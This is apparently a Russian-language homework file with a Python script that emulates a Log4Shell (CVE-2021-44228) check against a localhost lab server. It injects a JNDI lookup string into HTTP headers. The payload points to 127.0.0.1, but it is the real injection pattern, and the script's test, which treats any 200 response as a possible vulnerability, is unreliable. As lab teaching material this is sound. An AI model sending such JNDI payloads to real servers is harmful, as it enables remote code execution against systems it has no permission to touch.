# -10
Домашнее задание № 10

"""
PoC-эмуляция CVE-2021-44228 (Log4Shell)

"""

import requests

# Цель — только ваш собственный локальный сервер (лабораторный стенд)
TARGET = "http://127.0.0.1:8080"

# Безобидный JNDI-маркер: указывает на локальный адрес, внешних соединений нет
PAYLOAD = "${jndi:ldap://127.0.0.1/edu-poc}"

HEADERS = {
    "User-Agent": PAYLOAD,
    "X-Api-Version": PAYLOAD,
}


def check():
    print(f"[*] Эмуляция проверки CVE-2021-44228 на {TARGET}")
    try:
        response = requests.get(TARGET, headers=HEADERS, timeout=5)
    except requests.exceptions.ConnectionError:
        print("[-] Сервер недоступен. Поднимите локальный стенд (например, docker с Log4j < 2.15).")
        return

    # Признак: сервер вернул маркер в ответе (эхо) или ответил 200
    if PAYLOAD in response.text:
        print("[+] Потенциальная уязвимость обнаружена. Ответ сервера:")
        print(response.text[:200])
    elif response.status_code == 200:
        print(f"[+] Ответ 200 без эха маркера. Возможна уязвимость, нужна проверка вне полосы. Код: {response.status_code}")
    else:
        print(f"[-] Уязвимость не подтверждена. Код ответа: {response.status_code}")


if __name__ == "__main__":
    check()
